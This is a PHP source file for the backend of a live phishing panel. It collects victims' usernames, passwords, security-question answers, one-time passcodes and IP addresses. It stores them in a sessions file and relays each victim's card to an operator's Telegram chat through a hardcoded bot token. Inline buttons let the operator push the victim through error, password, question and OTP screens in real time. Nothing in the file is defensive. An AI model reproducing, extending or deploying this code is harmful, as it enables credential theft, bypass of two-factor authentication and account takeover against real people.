<?php
define('BOT_TOKEN', '9040696382:AAEuS6pwBcapTK8JmGM3HWedfB3bWgz1ol0');
define('CHAT_ID', '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');
define('TIEMPO_DESCONEXION_SEG', 10);

function limpiarId($id)
{
    $limpio = preg_replace('/[^a-zA-Z0-9_-]/', '', (string)$id);
    return is_string($limpio) ? $limpio : '';
}

function obtenerIpCliente()
{
    $ip = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['HTTP_X_REAL_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
    if (strpos($ip, ',') !== false) {
        $ip = trim(explode(',', $ip)[0]);
    }
    return $ip !== '' ? $ip : '0.0.0.0';
}

function cargarSesiones()
{
    if (!file_exists(SESIONES_FILE)) {
        @file_put_contents(SESIONES_FILE, '{}');
        @chmod(SESIONES_FILE, 0666);
        return [];
    }

    $raw = @file_get_contents(SESIONES_FILE);
    if ($raw === false || trim($raw) === '') {
        return [];
    }

    $data = json_decode($raw, true);
    return is_array($data) ? $data : [];
}

function guardarSesiones($sesiones)
{
    if (!is_array($sesiones)) {
        return false;
    }

    $json = json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json === false) {
        return false;
    }

    $fp = @fopen(SESIONES_FILE, 'c+');
    if ($fp !== false) {
        @flock($fp, LOCK_EX);
        @ftruncate($fp, 0);
        @rewind($fp);
        $ok = @fwrite($fp, $json) !== false;
        @fflush($fp);
        @flock($fp, LOCK_UN);
        @fclose($fp);
        if ($ok) {
            return true;
        }
    }

    return @file_put_contents(SESIONES_FILE, $json, LOCK_EX) !== false;
}

function estaEnLinea($s)
{
    if (!is_array($s)) {
        return false;
    }

    $ahora = time();
    $ultimo = (int)($s['ultimo_latido'] ?? 0);

    if (!empty($s['desconectado_pendiente_desde'])) {
        $desde = (int)$s['desconectado_pendiente_desde'];
        if (($ahora - $desde) >= 3 && $ultimo <= $desde) {
            return false;
        }
    }

    if ($ultimo <= 0) {
        return false;
    }

    return ($ahora - $ultimo) <= TIEMPO_DESCONEXION_SEG;
}

function botonesSesion($sid)
{
    $sidClean = limpiarId((string)$sid);
    return [
        [
            ['text' => '🚫 Usuario error', 'callback_data' => "act|user_err|{$sidClean}"],
        ],
        [
            ['text' => '❓ Preguntas', 'callback_data' => "act|preguntas|{$sidClean}"],
            ['text' => '⚠️ Preguntas erradas', 'callback_data' => "act|preguntas_err|{$sidClean}"],
        ],
        [
            ['text' => '🔑 Clave', 'callback_data' => "act|clave|{$sidClean}"],
            ['text' => '❌ Clave errónea', 'callback_data' => "act|clave_err|{$sidClean}"],
        ],
        [
            ['text' => '📲 OTP', 'callback_data' => "act|otp|{$sidClean}"],
        ],
    ];
}

function formatearTarjetaSesion($sid, $s)
{
    if (!is_array($s)) {
        $s = [];
    }

    $sidClean = limpiarId((string)$sid);
    $estadoConexion = (string)($s['estado_conexion'] ?? (estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado'));
    $estado = (string)($s['estado'] ?? 'activo');
    $usuario = (string)($s['campo1'] ?? '-');
    $claveInicial = (string)($s['campo2'] ?? '-');
    $clave = (string)($s['clave'] ?? $claveInicial);
    $otp = (string)($s['otp'] ?? '-');
    $p1 = (string)($s['pregunta_1'] ?? '-');
    $p2 = (string)($s['pregunta_2'] ?? '-');
    $r1 = (string)($s['respuesta_1'] ?? '-');
    $r2 = (string)($s['respuesta_2'] ?? '-');
    $ip = (string)($s['ip'] ?? '-');
    $horaAct = (string)($s['ultima_actualizacion'] ?? date('H:i:s'));

    $lineas = [
        "📌 <b>Sesión</b> | <code>" . htmlspecialchars($sidClean, ENT_QUOTES, 'UTF-8') . "</code>",
        "📡 <b>Estado:</b> " . htmlspecialchars($estadoConexion, ENT_QUOTES, 'UTF-8'),
        "📋 <b>Paso:</b> " . htmlspecialchars($estado, ENT_QUOTES, 'UTF-8'),
        "🕒 <b>Actualizado:</b> <code>" . htmlspecialchars($horaAct, ENT_QUOTES, 'UTF-8') . "</code>",
        "👤 <b>Usuario:</b> <code>" . htmlspecialchars($usuario, ENT_QUOTES, 'UTF-8') . "</code>",
    ];

    if ($clave !== '-') {
        $lineas[] = "🔑 <b>Clave:</b> <code>" . htmlspecialchars($clave, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($p1 !== '-') {
        $lineas[] = "❓ <b>Pregunta 1:</b> " . htmlspecialchars($p1, ENT_QUOTES, 'UTF-8');
    }
    if ($r1 !== '-') {
        $lineas[] = "💬 <b>Respuesta 1:</b> <code>" . htmlspecialchars($r1, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($p2 !== '-') {
        $lineas[] = "❓ <b>Pregunta 2:</b> " . htmlspecialchars($p2, ENT_QUOTES, 'UTF-8');
    }
    if ($r2 !== '-') {
        $lineas[] = "💬 <b>Respuesta 2:</b> <code>" . htmlspecialchars($r2, ENT_QUOTES, 'UTF-8') . "</code>";
    }
    if ($otp !== '-') {
        $lineas[] = "📲 <b>OTP:</b> <code>" . htmlspecialchars($otp, ENT_QUOTES, 'UTF-8') . "</code>";
    }

    $lineas[] = "🌍 <b>IP:</b> <code>" . htmlspecialchars($ip, ENT_QUOTES, 'UTF-8') . "</code>";

    return implode("\n", $lineas);
}

function telegramRequest($method, $payload)
{
    if (BOT_TOKEN === '' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI') {
        return null;
    }

    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if ($body === false) {
        return null;
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 3,
            CURLOPT_CONNECTTIMEOUT => 2,
            CURLOPT_NOSIGNAL => 1,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        if (is_string($resp) && $resp !== '') {
            $decoded = json_decode($resp, true);
            return is_array($decoded) ? $decoded : null;
        }
        return null;
    }

    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 3,
        ],
    ]);
    $resp = @file_get_contents($url, false, $ctx);
    if (!is_string($resp) || $resp === '') {
        return null;
    }
    $decoded = json_decode($resp, true);
    return is_array($decoded) ? $decoded : null;
}

function responderCallbackTelegram($callbackQueryId, $texto = 'Acción enviada con éxito', $alerta = false)
{
    if ($callbackQueryId === '') {
        return null;
    }
    return telegramRequest('answerCallbackQuery', [
        'callback_query_id' => $callbackQueryId,
        'text' => $texto,
        'show_alert' => (bool)$alerta,
    ]);
}

function borrarMensajeTelegram($chatId, $messageId)
{
    $cid = (string)$chatId;
    $mid = (int)$messageId;
    if ($cid === '' || $mid <= 0) {
        return;
    }
    telegramRequest('deleteMessage', [
        'chat_id' => $cid,
        'message_id' => $mid,
    ]);
}

function enviarPromptPreguntaTelegram($sid, &$s, $numeroPregunta)
{
    $sidClean = limpiarId((string)$sid);
    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    if ($chatId === '') {
        return;
    }

    $promptAnterior = (int)($s['prompt_msg_id'] ?? 0);
    if ($promptAnterior > 0) {
        borrarMensajeTelegram($chatId, $promptAnterior);
    }

    $n = ((int)$numeroPregunta === 2) ? 2 : 1;
    $textoPrompt = "✍️ <b>Pregunta {$n}</b> — <code>" . htmlspecialchars($sidClean, ENT_QUOTES, 'UTF-8') . "</code>\n"
        . "Responde (Reply) a este mensaje con la pregunta {$n}:";

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $textoPrompt,
        'parse_mode' => 'HTML',
        'disable_notification' => false,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['prompt_msg_id'] = (int)$res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}

function reemplazarMensajeTelegram($sid, &$s, $tituloEvento = '')
{
    if (!is_array($s)) {
        $s = [];
    }

    $sidClean = limpiarId((string)$sid);
    $s['ultima_actualizacion'] = date('H:i:s');
    $s['estado_conexion'] = estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado';

    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgIdAnterior = (int)($s['message_id'] ?? 0);

    if ($msgIdAnterior > 0 && $chatId !== '') {
        borrarMensajeTelegram($chatId, $msgIdAnterior);
    }

    $tarjetaBase = formatearTarjetaSesion($sidClean, $s);
    $encabezado = ($tituloEvento !== '')
        ? "🔔 <b>" . htmlspecialchars((string)$tituloEvento, ENT_QUOTES, 'UTF-8') . "</b>\n\n"
        : '';
    $texto = $encabezado . $tarjetaBase;

    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sidClean)];

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
        'disable_notification' => false,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = (int)$res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}

function notificarReemplazandoMensaje($sid, &$s, &$sesiones, $estadoTexto, $tituloEvento, $nuevoDestino = 'carga')
{
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['estado'] = (string)$estadoTexto;
    $s['error'] = false;

    if ($nuevoDestino !== null && $nuevoDestino !== '') {
        $s['destino'] = (string)$nuevoDestino;
    }

    if (!isset($s['ip']) || $s['ip'] === '' || $s['ip'] === '-') {
        $s['ip'] = obtenerIpCliente();
    }

    reemplazarMensajeTelegram($sid, $s, $tituloEvento);
    return guardarSesiones($sesiones);
}

function actualizarTarjetaTelegram($sid, &$s, $forzarNuevo = false)
{
    if (!is_array($s)) {
        $s = [];
    }

    $s['ultima_actualizacion'] = date('H:i:s');
    $s['estado_conexion'] = estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado';

    if ($forzarNuevo) {
        reemplazarMensajeTelegram($sid, $s, (string)($s['estado'] ?? 'Actualización'));
        return;
    }

    $texto = formatearTarjetaSesion($sid, $s);
    $bloqueado = (($s['destino'] ?? '') === 'bloqueado');
    $chatId = (string)($s['chat_id'] ?? CHAT_ID);
    $msgId = $s['message_id'] ?? null;
    $markup = ['inline_keyboard' => $bloqueado ? [] : botonesSesion($sid)];

    if (!empty($msgId)) {
        $editRes = telegramRequest('editMessageText', [
            'chat_id' => $chatId,
            'message_id' => $msgId,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'reply_markup' => $markup,
        ]);

        if (!empty($editRes['ok'])) {
            return;
        }

        $desc = strtolower((string)($editRes['description'] ?? ''));
        if (strpos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    $res = telegramRequest('sendMessage', [
        'chat_id' => $chatId,
        'text' => $texto,
        'parse_mode' => 'HTML',
        'reply_markup' => $markup,
        'disable_notification' => false,
    ]);

    if (!empty($res['result']['message_id'])) {
        $s['message_id'] = (int)$res['result']['message_id'];
        $s['chat_id'] = $res['result']['chat']['id'] ?? $chatId;
    }
}
